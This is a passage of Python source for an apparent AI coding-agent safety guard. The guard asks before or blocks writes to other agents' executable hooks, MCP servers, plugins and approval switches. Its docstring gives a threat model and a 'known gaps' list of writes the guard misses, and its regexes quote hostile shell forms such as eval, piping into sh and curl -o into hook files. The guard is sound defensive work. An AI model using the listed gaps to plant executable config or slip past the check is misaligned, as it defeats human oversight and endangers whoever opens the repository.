    i, n = 0, min(len(toks), 256)
    while i < n:
        t = toks[i].lstrip("({!\\").rstrip(")}")
        if not t:
            i += 1
            continue
        if re.match(r"^\w+=", t):
            i += 1
            continue
        base = t.rsplit("/", 1)[-1].lower()
        if base in _AXC_WRAPPERS:
            vopts = _AXC_VALUE_OPTS.get(base, ())
            i += 1
            while i < n and (toks[i].startswith("-") or re.fullmatch(r"\d[\w.]*", toks[i])
                             or re.match(r"^\w+=", toks[i])):
                i += 2 if (toks[i] in vopts and i + 1 < n) else 1
            continue
        return base, toks[i + 1:n]
    return "", []


def _agent_exec_editor_cmd(clause: str) -> bool:
    """The simple command's own command word is an editor / patch / touch /
    sponge."""
    word, _ = _agent_exec_command_word(clause)
    return bool(word and _AXC_EDITOR_RE.fullmatch(word))


# An interpreter's own inline-code argument (QA round 3: matching the whole
# command asked on `grep 'spawn(' .opencode/plugin/x.ts && node --version`).
_AXC_INTERP_CODE_RE = re.compile(
    r"\b(?:python[0-9.]*|pypy[0-9.]*|node|nodejs|tsx|ts-node|deno|bun|ruby|perl|php|pwsh|powershell|osascript)\b"
    r"[^|;&\n]{0,200}?\s(?:-[a-zA-Z]{0,4}[ceErp]|--eval|--print|-Command|eval)(?=\s)",
    re.IGNORECASE)


def _agent_exec_code_arg(text: str, pos: int) -> str:
    """The single shell argument starting at ``pos`` (after blanks): a quoted
    string up to its closing quote (backslash-escaped quotes skipped inside
    double quotes; an unterminated one runs to the end of the line), else one
    bare token. Bounded: never more than 20,000 characters."""
    n = len(text)
    while pos < n and text[pos] in " \t":
        pos += 1
    if pos >= n:
        return ""
    q = text[pos]
    if q in "'\"":
        k = pos + 1
        end = min(n, pos + 20_000)
        while k < end:
            c = text[k]
            if c == "\\" and q == '"':
                k += 2
                continue
            if c == q or c == "\n":
                break
            k += 1
        return text[pos + 1:k]
    m = re.match(r"\S{1,20000}", text[pos:pos + 20_000])
    return m.group(0) if m else ""


# An interpreter reading its program from stdin: `python3 - <<EOF`, `| node`.
_AXC_INTERP_NAME_RE = re.compile(
    r"(?:python[0-9.]*|pypy[0-9.]*|ipython[0-9.]*|node|nodejs|tsx|ts-node|deno|bun|ruby|perl|php|pwsh"
    r"|powershell|osascript)", re.IGNORECASE)
_AXC_STAGE_SPLIT_RE = re.compile(r"(\|&|\|\|?|&&|(?<!>)&(?!>)|;|\n)")
# Each interpreter's own inline-code flags (QA round 6: python's -E and
# node/ruby's -r are not inline code).
_AXC_INLINE_FLAGS = (
    (re.compile(r"python[0-9.]*", re.I), re.compile(r"-[a-zA-Z]{0,6}c\S*")),
    (re.compile(r"node|nodejs|deno|bun|tsx|ts-node", re.I), re.compile(r"-[a-zA-Z]{0,6}[ep]\S*|--eval\S*|--print\S*")),
    (re.compile(r"ruby", re.I), re.compile(r"-[a-zA-Z]{0,6}e\S*")),
    (re.compile(r"perl", re.I), re.compile(r"-[a-zA-Z]{0,6}[eE]\S*")),
    (re.compile(r"php", re.I), re.compile(r"-[a-zA-Z]{0,6}r\S*")),
    (re.compile(r"pwsh|powershell", re.I), re.compile(r"-(?:c|Command|EncodedCommand|e)\b\S*", re.I)),
    (re.compile(r"osascript", re.I), re.compile(r"-e\S*")),
)


def _agent_exec_stdin_interp(raw: str) -> bool:
    """Some simple command's own command word is an interpreter reading its
    program from stdin: piped into (`... | timeout 5 python3 -X utf8`), fed
    by `<`/heredoc, or told so (`-`, `/dev/stdin`). Linear token scan (QA
    round 5: a regex form was quadratic on runs of newlines)."""
    prev = ""
    for part in _AXC_STAGE_SPLIT_RE.split(raw[:normalize._MAX])[:4096]:
        if _AXC_STAGE_SPLIT_RE.fullmatch(part):
            prev = part
            continue
        word, rest = _agent_exec_command_word(part)
        if word and _AXC_INTERP_NAME_RE.fullmatch(word):
            explicit = "-" in rest or "/dev/stdin" in rest
            flags_re = next((f for w, f in _AXC_INLINE_FLAGS if w.fullmatch(word)), None)
            inline = bool(flags_re and any(flags_re.fullmatch(t) for t in rest if t.startswith("-")))
            if explicit or (not inline and (prev in ("|", "|&") or "<" in part)):
                return True
        prev = ""
    return False


def _agent_exec_interp_write(raw: str, noise: str, names_re) -> bool:
    """An interpreter's own inline code (its ``-c``/``-e`` argument), or a
    program it reads from stdin (heredoc / pipe), both names a target and
    calls a write API. Bounded work: at most 64 interpreter occurrences, each
    scanning one argument (QA round 4: a 20 KB window per match was quadratic
    and ran into the next rendering of the command)."""
    for idx, m in enumerate(_AXC_INTERP_CODE_RE.finditer(noise[:200_000])):
        if idx >= 64:
            return bool(names_re.search(noise))       # pathological: the safe direction
        code = _agent_exec_code_arg(noise, m.end())
        if code and _AXC_INTERP_WRITE_RE.search(code) and names_re.search(code):
            return True
    head = raw[:normalize._MAX]
    if _AXC_INTERP_WRITE_RE.search(head) and names_re.search(head) and _agent_exec_stdin_interp(head):
        return True
    return False


def _agent_exec_cli_hit(raw: str) -> bool:
    """CLI registration (``patterns.AGENT_EXEC_CLI_RE``) in the command or any
    de-obfuscated rendering -- as text, the same lenient trade-off
    ``MCP_CLI_ADD_RE`` makes for ``claude mcp add``: a commit message that
    quotes `qwen mcp add` asks too (QA round 3: blanking quoted strings hid
    `eval '...'`, `echo '...' | sh`, `su -c '...'`). Backslashes before
    letters and `${IFS}` are normalized away first."""
    c = normalize.scan_surface(raw, sep="\n")
    c = re.sub(r"\\(?=\w)", "", c)
    c = re.sub(r"\$\{?IFS\}?", " ", c)
    return bool(patterns.AGENT_EXEC_CLI_RE.search(c))


def _agent_exec_clause_write(clause: str, names_re, parent_ok: bool) -> bool:
    """True when this simple command WRITES a path ``names_re`` matches."""
    hits = list(names_re.finditer(clause))
    if not hits:
        if not parent_ok:
            return False
        # whole-directory placement: `cp -r x .cursor/`, `tar xf a -C .cursor`
        if _AXC_PLACE_RE.search(clause) and any(
                patterns.AGENT_EXEC_PARENT_OPERAND_RE.match(t.strip("'\"").split("=", 1)[-1])
                for t in clause[:20000].split()):
            return True
        if not (_AXC_COPY_CMD_RE.search(clause) or patterns.ARCHIVE_SYNC_VERB_RE.search(clause)):
            return False
        try:
            toks = shlex.split(clause, posix=True)
        except Exception:
            return True
        ops = [t for t in toks[1:] if not t.startswith("-")]
        return any(patterns.AGENT_EXEC_PARENT_DIR_RE.search(" " + t.rstrip("/\\") + " ")
                   for t in ops[1:]) or bool(re.search(
                       r"(?:\s-[Cdt]|--(?:directory|target-directory)=?)\s*['\"]?\S*"
                       + r"(?:\.(?:cursor|windsurf|kiro|amazonq|opencode|gemini|qwen|codex|github))",
                       clause, re.IGNORECASE))
    if len(hits) > 64:
        return True                      # pathological: bounded work, the safe direction
    for m in hits:
        # start of the whole operand the match sits in (`/r/.cursor/hooks.json`)
        s = m.start() + (1 if clause[m.start():m.start() + 1] in " \t'\"/\\=<>(:,;&|" else 0)
        while s > 0 and clause[s - 1] not in " \t<>|;&=":
            s -= 1
        # `> path`, `>>path`, `tee -a path`, `-o path`, `--output=path`, `of=path`
        lead = clause[:s]
        if _AXC_OUT_OP_RE.search(lead) or _AXC_GLUED_OUT_RE.match(clause, s):
            # the read-only exemption covers short options only, and never a
            # clause that runs another command (`find -exec curl -o ...`)
            if (re.search(r">|\btee\b|\bof=|--[\w-]+=?\s*['\"]?$", lead[-400:])
                    or re.search(r"\s-(?:exec|execdir|ok|okdir|fprint0?|fprintf|fls|out|outfile)\b", clause)
                    or _agent_exec_command_word(clause)[0] not in _AXC_READONLY_WORDS):
                return True
    if (_AXC_INPLACE_RE.search(clause)
            or patterns.FORCED_LINK_WRITE_RE.search(clause)
            or patterns.DESTRUCTIVE_DELETE_RE.search(clause)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(clause)
            or _AXC_GIT_WRITE_RE.search(clause)
            or _agent_exec_restore_writes(clause)
            or _AXC_PLACE_RE.search(clause)
            or _agent_exec_editor_cmd(clause)
            or re.search(r"\b(?:set-content|out-file|add-content|sc)\b", clause, re.IGNORECASE)
            or re.search(r"\bof=", clause)):
        return True
    if _AXC_COPY_CMD_RE.search(clause) or re.search(r"\b(?:rm|unlink|shred|del|erase|remove-item|ri)\b",
                                                     clause, re.IGNORECASE):
        if re.search(r"\b(?:rm|unlink|shred|del|erase|remove-item|ri)\b", clause, re.IGNORECASE):
            return True
        try:
            toks = shlex.split(clause, posix=True)
        except Exception:
            return True
        ops = [t for t in toks if not t.startswith("-")]
        # drop the command word (and wrappers) up to the copy verb
        idx = next((i for i, t in enumerate(ops)
                    if re.fullmatch(r"(?:.*[/\\])?(?:cp|mv|ln|install|rsync|copy|move|copy-item"
                                    r"|move-item|cpi|mi|scp|ditto)", t, re.IGNORECASE)), None)
        if idx is None:
            return True
        ops = ops[idx + 1:]
        if not ops:
            return False
        if re.search(r"(?:^|\s)(?:-t|--target-directory)(?:\s|=)", clause):
            return True
        # the target is written unless it is only the (first) source operand
        return any(names_re.search(" " + t + " ") for t in ops[1:]) or len(ops) == 1
    if re.search(r"\b(?:python[0-9.]*|node|deno|bun|ruby|perl|php|pwsh|powershell)\b", clause, re.IGNORECASE) \
            and _AXC_INTERP_WRITE_RE.search(clause):
        return True
    return False


_AXC_HOME_DEST_RE = re.compile(
    r"^(?:\.|~|\$\{?HOME\}?|/root|/home/[^/\s]{1,64}|/Users/[^/\s]{1,64}|[A-Za-z]:\\Users\\[^\\\s]{1,64})[/\\]*$")


_AXC_HOME_ROOT_RE = re.compile(
    r"^(?:/home/_h|/root|/home/[^/\\\s]{1,64}|/Users/[^/\\\s]{1,64}|[A-Za-z]:\\Users\\[^\\\s]{1,64})$")


def _agent_exec_abs_parts(ev: Event, dest: str) -> list:
    """Normalized components of dest, joined onto the cwd when relative."""
    parts = _agent_exec_norm_path(dest)
    if (not parts or parts[0] != "/") and ev.cwd and str(ev.cwd).startswith("/"):
        parts = _agent_exec_norm_path(str(ev.cwd).rstrip("/") + "/" + dest)
    return parts


def _agent_exec_place_dest_ok(ev: Event, dest: str) -> bool:
    """A copy destination that someone's agent will load from: under the home
    dir, the cwd, or a relative path -- not /tmp or a backup location
    elsewhere. Judged on normalized components (QA round 14: `//home/u`,
    `/../root`, `../`)."""
    parts = _agent_exec_abs_parts(ev, dest)
    if not parts:
        return True
    if parts[0] != "/":
        return parts[0] != ".."
    real = parts[1:]
    if real[:1] == ["root"] or (len(real) >= 2 and real[0] in ("home", "Users")):
        return True
    # at or under the cwd -- whatever the cwd is, /tmp and / included: the
    # project-root config dir is what the agent loads there (QA round 15)
    cwd = _agent_exec_norm_path(str(ev.cwd)) if ev.cwd else []
    return bool(cwd and parts[:len(cwd)] == cwd)


_AXC_CONFIG_DIR_NAMES = frozenset((
    ".cursor", ".windsurf", ".kiro", ".amazonq", ".roo", ".kilocode", ".continue", ".opencode",
    ".gemini", ".qwen", ".codex", ".zed", ".junie", ".factory", ".openhands", ".amp", ".augment",
    ".copilot", ".clinerules", ".trae"))
_AXC_CONFIG_DIR_PAIRS = frozenset((
    (".github", "hooks"), (".aws", "amazonq"), (".config", "opencode"), (".config", "amp"),
    (".config", "goose"), (".config", "zed"), (".codeium", "windsurf")))


def _agent_exec_norm_path(p: str) -> list:
    """Path components, with `~`/$HOME as /home/_h, `.` and empty parts dropped
    and `..` applied -- bounded, no regex backtracking (QA round 13)."""
    p = re.sub(r"^(?:~|\$\{?HOME\}?)(?=[/\\]|$)", "/home/_h", p[:4096])
    p = re.sub(r"^~([\w.-]{1,64})(?=[/\\]|$)", r"/home/\1", p)
    absolute = p.startswith(("/", "\\"))
    out = []
    for c in re.split(r"[/\\]+", p)[:512]:
        c = c.rstrip(" .") if c not in (".", "..") else c
        if c in ("", "."):
            continue
        if c == ".." and out and out[-1] != "..":
            out.pop()
            continue
        if c == ".." and not out and absolute:
            continue                                      # `/..` is `/`
        out.append(c)
    return (["/"] if absolute else []) + out


def _agent_exec_effective_hit(dest: str, src: str, cwd: str = "") -> bool:
    """`dest/basename(src)` (a copy INTO a directory), or dest itself, is a
    dedicated path, or an agent config dir sitting where an agent loads it:
    the home dir, the project root (cwd), or `~/.config` for the XDG ones --
    not `~/backups/x/.codex` (QA round 12)."""
    cwd_parts = _agent_exec_norm_path(cwd) if cwd else None
    base = _agent_exec_norm_path(dest)
    name = _agent_exec_norm_path(src)[-1:] if src else []
    for parts in ((base + name) if name and name != ["/"] else base, base):
        if not parts or parts == ["/"]:
            continue
        flat = ("/" if parts[0] == "/" else "") + "/".join(x for x in parts if x != "/")
        if patterns.AGENT_EXEC_DEDICATED_RE.search(" " + flat + " "):
            return True
        low = [x.lower() for x in parts]
        if len(low) >= 2 and (low[-2], low[-1]) in _AXC_CONFIG_DIR_PAIRS:
            pre = parts[:-2]
        elif low[-1] in _AXC_CONFIG_DIR_NAMES:
            pre = parts[:-1]
        else:
            continue
        real = [x for x in pre if x != "/"]
        if not pre:
            return True                                  # relative: the project root
        if cwd_parts and pre == cwd_parts:
            return True
        if pre and pre[0] == "/" and (
                (len(real) == 2 and real[0] in ("home", "Users")) or real == ["root"]):
            return True
    return False


def _agent_exec_copy_dir_into_place(ev: Event, clause: str, base="") -> bool:
    """A copy/move/link whose effective destination -- ``dest/basename(src)``
    -- is an agent config dir or dedicated path, where dest is the home dir,
    the cwd or inside it: `cp -r .codex ~/`, `cp -r /tmp/t/.gemini/extensions
    ~/.gemini`, `cp /tmp/x/hooks.json .cursor/` (QA rounds 10-11). ``base`` is
    one cd base or a list of them; the clause is parsed once for all (QA
    round 15)."""
    bases = list(base) if isinstance(base, (list, tuple)) else [base]
    clause = re.sub(r"\$\(|[()`]", " ", clause)       # `(cp ...)`, `$(cp ...)` (QA round 12)
    clone = re.search(r"\bgit\b[^|;&\n]{0,200}\sclone\b", clause, re.IGNORECASE)
    if not (_AXC_COPY_CMD_RE.search(clause) or clone):
        return False
    try:
        toks = shlex.split(clause, posix=True)
    except Exception:
        return False
    if clone:
        ops, rest, k = [], toks[toks.index("clone") + 1:] if "clone" in toks else [], 0
        while k < len(rest):
            t = rest[k]
            if t in ("--depth", "-b", "--branch", "-o", "--origin", "-c", "--config", "--reference",
                     "-j", "--jobs", "--filter", "--template", "--separate-git-dir", "-u",
                     "--upload-pack", "--shallow-since", "--shallow-exclude", "--reference-if-able",
                     "--server-option", "--bundle-uri"):
                k += 2
                continue
            if not t.startswith("-"):
                ops.append(t)
            k += 1
        if not ops:
            return False
        dest = ops[1] if len(ops) > 1 else re.sub(r"\.git$", "", ops[0].rstrip("/").rsplit("/", 1)[-1])
        for b in bases:
            d = dest
            if not d.startswith(("/", "~", "$")):
                root = b or str(ev.cwd or "")
                d = (root.rstrip("/") + "/" + d) if root else d
            if _agent_exec_place_dest_ok(ev, d) and _agent_exec_effective_hit(d, "", str(ev.cwd or "")):
                return True
        return False
    idx = next((i for i, t in enumerate(toks)
                if re.fullmatch(r"(?:.*[/\\])?(?:cp|mv|ln|install|rsync|copy|move|copy-item"
                                r"|move-item|cpi|mi|scp|ditto)", t, re.IGNORECASE)), None)
    if idx is None:
        return False
    toks = toks[idx + 1:idx + 1 + 256]
    target_dir, ops, k = None, [], 0
    while k < len(toks):
        t = toks[k]
        if (t in ("-t", "--target-directory") or re.fullmatch(r"-[a-zA-Z]{1,8}t", t)) and k + 1 < len(toks):
            target_dir = toks[k + 1]
            k += 2
            continue
        if t.startswith("--target-directory="):
            target_dir = t.split("=", 1)[1]
        elif not t.startswith("-"):
            ops.append(t)
        k += 1
    if target_dir is not None:
        dest, srcs = target_dir, ops
    elif len(ops) >= 2:
        dest, srcs = ops[-1], ops[:-1]
    else:
        return False
    names = list(dict.fromkeys(_agent_exec_norm_path(x)[-1] if _agent_exec_norm_path(x) else ""
                               for x in srcs[:64]))
    raw_dest = dest
    if dest.startswith(("/", "~", "$", "\\")) or re.match(r"^[A-Za-z]:", dest):
        bases = bases[:1]                  # an absolute destination ignores the cd base
    for b in bases:
        dest = raw_dest
        if b and not dest.startswith(("/", "~", "$", "\\")) and not re.match(r"^[A-Za-z]:", dest):
            dest = b.rstrip("/") + "/" + dest
        absd = _agent_exec_abs_parts(ev, dest)
        if absd and absd[0] == "/":
            dest = "/" + "/".join(absd[1:])
        if not _agent_exec_place_dest_ok(ev, dest):
            continue
        if any(_agent_exec_effective_hit(dest, n, str(ev.cwd or "")) for n in names if n):
            return True
    return False


def _agent_exec_shell_hit(ev: Event, cmd: str) -> str:
    """'' or the tier ('dedicated'/'mixed') of the agent exec-config path this
    shell command writes. ``cmd`` is the de-obfuscated scan surface."""
    # `-o.cursor/hooks.json` / `-sLo.x`: give a glued output operand the same
    # boundary a spaced one has (QA round 7)
    # -- only when the glued text is path-like, so `openssl ... -out PATH`
    # stays one option (QA round 9)
    cmd = re.sub(r"((?:^|\s)(?-i:-[a-zA-Z]{0,8}?[oOP]))(?=[.~/\\]|[\w-]{0,200}[./\\])", r"\1 ", cmd)
    kind = patterns.agent_exec_path_hit(cmd)
    inside = _agent_exec_inside_parent(ev, cmd)
    if inside:
        # `cd .cursor && curl -ohooks.json URL`, `cd .opencode && curl -sLoplugin`
        cmd = re.sub(r"((?:^|\s)(?-i:-[a-zA-Z]{0,8}?[oOP]))(?=(?:hooks|mcp|settings|environment|cli"
                     r"|cli-config|mcp-config|config|opencode|setup|pre-commit|plugins?|tools?"
                     r"|extensions|mcpServers|agents|cli-agents)\b)", r"\1 ", cmd)
        if _agent_exec_inside_dedicated(ev, cmd):
            cmd = re.sub(r"((?:^|\s)(?-i:-[a-zA-Z]{0,8}?[oOP]))(?=[\w@][\w@.-]{0,200}\.\w{1,10}(?:\s|$))",
                         r"\1 ", cmd)
    noise = patterns.AGENT_RULES_FD_NOISE_RE.sub(" ", cmd)
    # copy/move/clone into place, resolved by destination (QA round 12: this
    # must not depend on a config-dir NAME appearing in the command text)
    if _AXC_COPY_CMD_RE.search(noise) or re.search(r"\bclone\b", noise):
        seen, budget = set(), [3000]
        # the same event with no cwd: a relative destination then counts as
        # the project root -- used once the possible cd bases are too many to
        # track (QA round 16)
        ev_nocwd = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args=ev.args, cwd=None)
        lines = noise[:200_000].split("\n")
        for rendering in lines:
            # every `cd` base that MAY be in effect before each clause: a cd
            # replaces the bases only when chained with `&&` outside a
            # subshell; after `;`/`||`/`|`/`&`, or in `( )`, it may not have
            # happened, so the old bases stay too (QA round 14)
            bases, overflow = [""], False
            pieces = _AXC_SEP_KEEP_RE.split(rendering)
            for pi in range(0, len(pieces), 2):
                clause = pieces[pi]
                sep = pieces[pi + 1] if pi + 1 < len(pieces) else ""
                cdm = re.match(r"^\s*([({]?)\s*(?:builtin\s+|command\s+)?(?:cd|pushd|chdir)"
                               r"(?:\s+-[LPe@]{1,3})*(?:\s+(\S{1,1024}))?\s*[)}]?\s*$", clause)
                if cdm:
                    d = (cdm.group(2) or "").strip("'\"")
                    if d in ("--", "~"):
                        d = "~"
                    new = []
                    for b in bases:
                        if d in ("", "-") or d.startswith(("/", "~", "$")):
                            new.append("" if d in ("", "-") else d)
                        else:
                            root = b or str(ev.cwd or "")
                            new.append((root.rstrip("/") + "/" + d) if root else d)
                    merged = list(dict.fromkeys(new if (sep == "&&" and not cdm.group(1)) else bases + new))
                    if len(merged) > 4 or any(len(b) > 2048 for b in merged):
                        overflow = True
                        merged = merged[:2] + merged[-2:]
                    bases = merged
                    continue
                if not (_AXC_COPY_CMD_RE.search(clause) or "clone" in clause):
                    continue
                key = (clause.strip(), tuple(bases), overflow)
                if key in seen:
                    continue
                seen.add(key)
                budget[0] -= len(bases) + 1 + sum(len(b) for b in bases) // 256
                if budget[0] < 0:
                    return kind or "dedicated"   # pathological: bounded work, the safe direction
                if _agent_exec_copy_dir_into_place(ev, clause, bases):
                    return kind or "dedicated"
                if overflow and _agent_exec_copy_dir_into_place(ev_nocwd, clause, [""]):
                    return kind or "dedicated"
    if not kind and not inside and not patterns.AGENT_EXEC_PARENT_DIR_RE.search(noise):
        return ""
    names = [patterns.AGENT_EXEC_DEDICATED_RE, patterns.AGENT_EXEC_MIXED_RE]
    if inside:
        names.append(patterns.AGENT_EXEC_BARE_NAME_RE)
        if _agent_exec_inside_dedicated(ev, cmd):
            names.append(_AXC_REL_OPERAND_RE)
    joined = bool(_AXC_JOINED_RE.search(noise))
    # An interpreter one-liner's own code may contain `;` (split into clauses
    # below), so test it against the whole command.
    for names_re in names:
        if _agent_exec_interp_write(_cmd(ev), noise, names_re):
            return kind or "dedicated"
        if joined and names_re.search(noise) and (
                patterns.WRITE_REDIRECT_RE.search(noise) or patterns.COPY_WRITE_VERB_RE.search(noise)
                or patterns.DELETE_OR_MOVE_VERB_RE.search(noise) or patterns.INPLACE_WRITE_RE.search(noise)
                or patterns.ARCHIVE_SYNC_VERB_RE.search(noise) or _AXC_GIT_WRITE_RE.search(noise)):
            return kind or "dedicated"
        for clause in _AXC_CLAUSE_RE.split(noise[:200_000])[:4096]:
            if _agent_exec_clause_write(clause, names_re, parent_ok=(names_re is names[0])):
                return kind or "dedicated"
    return ""


def _agent_exec_defer_to_rules(ev: Event, policy) -> bool:
    """A path on both this surface and agent-rules-protect's (`.clinerules/
    hooks/`) whose content agent-rules hard-DENIES (hidden characters): stay
    silent so the later DENY is not downgraded to this ASK (QA round 1)."""
    try:
        d = rule_agent_rules_protect(ev, policy)
    except Exception:
        return False
    return bool(d is not None and d.action == Action.DENY)


def _agent_exec_shell_allowed(ev: Event, cfg: dict, raw: str) -> bool:
    """Shell `allow`: blank out every allow-regex match, then re-check. The
    command is allowed only if nothing it still writes is a target -- an
    allow-listed path elsewhere in the command does not wave through a second,
    unlisted target (QA round 1)."""
    if len(raw) > normalize._MAX:
        return False                     # past the scan window: never allow by policy (QA round 2)
    text = raw
    hit = False
    for pat in (cfg.get("allow") or []):
        try:
            text, n = re.subn(str(pat), " ", text, flags=re.IGNORECASE)
        except re.error:
            continue
        hit = hit or n > 0
    if not hit:
        return False
    return not _agent_exec_shell_hit(ev, normalize.scan_surface(text, sep="\n"))


def rule_agent_exec_config_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Gate writes to ANOTHER coding agent's EXECUTABLE configuration: the
    files where Cursor, Windsurf, Copilot, Kiro, Amazon Q, Cline/Roo/Kilo,
    Continue, OpenCode, Gemini/Qwen, Codex, Zed, Junie, Factory, OpenHands,
    Amp, Augment, Crush and Goose keep the hooks, MCP servers, plugins,
    extensions and setup scripts their runtime spawns by itself -- and the
    switches that turn off their own approval prompts. The full plan, threat
    model and surface list sit above ``patterns.AGENT_EXEC_DEDICATED_RE``.

    Why it matters: ``rule_agent_rules_protect`` covers the files another
    agent READS; this covers the files another agent RUNS. A planted
    ``.cursor/hooks.json`` / ``.kiro/hooks/*.kiro.hook`` / ``.codex/config.toml``
    ``notify`` / ``.opencode/plugin/*.ts`` / ``.gemini/settings.json``
    ``mcpServers`` executes with the next human's credentials the moment they
    open the repo in that agent -- outside every Aegis hook, with no model
    needing to be persuaded, and for everyone who clones.

    Decisions (``ask`` by default):
      - Edit/Write/MCP on a DEDICATED path (hooks files/dirs, non-Claude MCP
        server files, plugin/tool/extension dirs, setup scripts, CLI
        permission files);
      - Edit/Write/MCP on a MIXED settings file when the new text, the replaced
        text, or the file already on disk carries an exec/approval key
        (``mcpServers``, ``hooks``, ``notify``, ``command``, ``approval_policy``,
        ``sandbox_mode``, ``autoAccept``, ``always_allow_tool_actions``,
        ``trusted_folders``, ... -- ``patterns.AGENT_EXEC_CONFIG_KEY_RE``);
      - a shell command that writes either tier (redirect, tee, in-place edit,
        copy/move/link/delete, archive extract or copy into the agent's config
        directory, git checkout/apply, patch, editors, interpreter one-liners),
        including a relative name after a ``cd`` into, or from a cwd inside,
        one of those directories;
      - CLI registration MCP-config-protect's vendor list does not name
        (``qwen|amp|opencode|copilot|kiro-cli|droid|goose|auggie|q mcp add``,
        ``gemini|qwen extensions install|link``).

    Config (``policy.agent_exec_config``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path / command that skip the
    gate). Human escape: ``AEGIS_ALLOW_AGENT_EXEC_CONFIG=1`` set before launch,
    or a trailing ``# aegis-allow`` on the shell form; a spawned agent can use
    neither.

    Honest scope -- a path-string denylist like its siblings. Known gaps: an
    agent or config location not in the list above (new agents appear
    monthly); a path built from variables, globs or brace expansion; a write
    through a program this guard does not recognize as writing; a git
    operation that brings these files in without naming them (``git pull``
    of a branch that adds ``.cursor/hooks.json``); a content-blind copy or
    extract whose payload's file names never appear in the command
    (``cp -a /tmp/d/. ~/``, ``cp -r /tmp/d/.config ~/``, ``tar xzf p.tgz -C
    ~``, ``rsync -a /tmp/d/ ./``); a mixed settings-file edit
    whose new, old and on-disk text all lack an exec key (a value-only edit
    inside an array when the file is not on disk where the hook runs); a
    script that an existing hook/MCP entry already points at, living outside
    the dedicated directories (writing it is not recognized as exec-
    relevant). Shell matching is textual: ``cat .cursor/hooks.json > /tmp/x``
    does not ask (the redirect target is elsewhere), but some reads phrased
    with write-capable tools (``vim .cursor/hooks.json`` to view) do. An
    interpreter one-liner counts when its own ``-c``/``-e`` code both names a
    target and calls a write API (any ``;`` inside that code included); a
    script file the interpreter runs is not read. CLI registration is matched
    as text on every rendering, so a commit message or grep pattern that
    quotes ``qwen mcp add`` asks too (the trade-off ``MCP_CLI_ADD_RE`` makes
    for ``claude mcp add``; blanking quoted text hid ``eval '...'``). Editor/
    patch/touch/sponge count only as the simple command's own command word,
    found by skipping variable assignments and known wrappers (sudo, env,
    timeout, nice, then, ...); an unknown wrapper hides it. Shell
    ``allow`` regexes are blanked out of the command and the rest re-checked,
    so an allow-listed path does not wave through a second target. A path on
    both this surface and agent-rules-protect's (``.clinerules/hooks/``)
    defers to agent-rules' hidden-character DENY. Against a file already on
    disk only the strong exec keys count (``mcpServers``, ``hooks``,
    ``notify``, ``command``, approval/sandbox/trust switches), so a
    ``formatter`` or ``env`` setting elsewhere in the file does not make
    every later edit ask. Shell
    writes under ``.claude/``/``.vscode/``/``.mcp.json`` belong to other
    guards and are not repeated here. ``~/.vscode/extensions`` (an editor,
    not an agent) and ``xargs``-fed copy destinations are not covered.

    QA history: seventeen independent adversarial review rounds (bypass
    hunting, design / false-positive review, then verification of each
    round's fixes). They found and closed, among others: JSON ``\\u`` / JSONC
    comment / TOML quoted-key obfuscation of exec keys; a hidden-character
    DENY from agent-rules-protect being downgraded to this ASK; several
    quadratic or exponential regexes (wrapper skipping, interpreter windows,
    newline runs, slash runs) -- each replaced by a linear token scan or a
    bounded form; bundled download flags (``curl -fsSLo``); clone/download
    into plugin directories; staged config directories copied or moved into
    place (``cp -r /tmp/t/.codex ~/``, MCP ``move_file``), including after
    ``cd`` chains that may or may not have run; and false positives on
    ``git commit`` / ``grep`` / ``sort`` / backups. Round 17 passed with
    nothing at medium severity or above."""
    if ev.event != HookEvent.PRE_TOOL_USE:
        return None
    cfg = getattr(policy, "agent_exec_config", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "agent-exec-config-protect-monitor")
            return None
        return would

    why = ("another coding agent's runtime (Cursor, Copilot, Gemini, Codex, Kiro, Windsurf, "
           "OpenCode, ...) EXECUTES what this file defines -- hook commands, MCP servers, "
           "plugins, setup scripts -- or drops its own approval prompts because of it, the next "
           "time anyone opens this repo in that agent, outside every Aegis hook")
    remedy = ("Review the change before approving; a human can pre-approve by launching with "
              "AEGIS_ALLOW_AGENT_EXEC_CONFIG=1 -- a spawned agent cannot."
              if action == Action.ASK else
              "Blocked by policy (`agent_exec_config.mode: deny`); a human can launch with "
              "AEGIS_ALLOW_AGENT_EXEC_CONFIG=1 after review -- a spawned agent cannot.")

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        target, kind, forms = _agent_exec_target(ev)
        if not target and ev.action == ActionClass.MCP:
            # a shell-type MCP tool (`start_process`, `run_command`, ...):
            # judge its command string as a shell command (QA round 10)
            a = ev.args or {}
            if isinstance(a.get("args"), dict) and not any(
                    k in a for k in ("command", "cmd", "script")):
                a = a["args"]                        # one level of nesting
            for key in ("command", "cmd", "script", "shell_command", "commandLine", "command_line"):
                v = a.get(key)
                if isinstance(v, (list, tuple)) and all(isinstance(x, str) for x in v):
                    v = shlex.join(list(v)[:256])
                    if re.match(r"^\S*(?:ba|z|da|k)?sh\s+-\w*c\s", v):
                        try:
                            v = shlex.split(v)[2] if len(shlex.split(v)) > 2 else v
                        except Exception:
                            pass
                if isinstance(v, str) and v.strip():
                    wd = next((a.get(x) for x in ("cwd", "workdir", "working_directory",
                                                  "workingDirectory", "dir", "directory")
                               if isinstance(a.get(x), str) and a.get(x)), None)
                    sub = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": v},
                                     cwd=wd or ev.cwd)
                    d = rule_agent_exec_config_protect(sub, policy)
                    if d is not None:
                        return Decision(d.action, d.rule,
                                        d.message.replace("This command", f"MCP tool '{ev.tool}' runs a command that", 1))
                    break
            return None
        if not target:
            return None
        if os.environ.get("AEGIS_ALLOW_AGENT_EXEC_CONFIG"):
            return None
        if ev.action == ActionClass.MCP:
            op = re.sub(r"^git[_-]", "", str(ev.tool or "").split("__")[-1], flags=re.IGNORECASE)
            if _AGENT_RULES_READ_TOOL_RE.match(op) and not _AGENT_RULES_WRITE_WORD_RE.search(op):
                return None
        if kind == "mixed" and not _agent_exec_mixed_relevant(ev, forms):
            return None
        if _agent_exec_allowed_by_policy(cfg, [target] + [f for f in forms if f]):
            return None
        if (patterns.agent_rules_path_hit(_cmd(ev)[:normalize._MAX] + " " + " ".join(
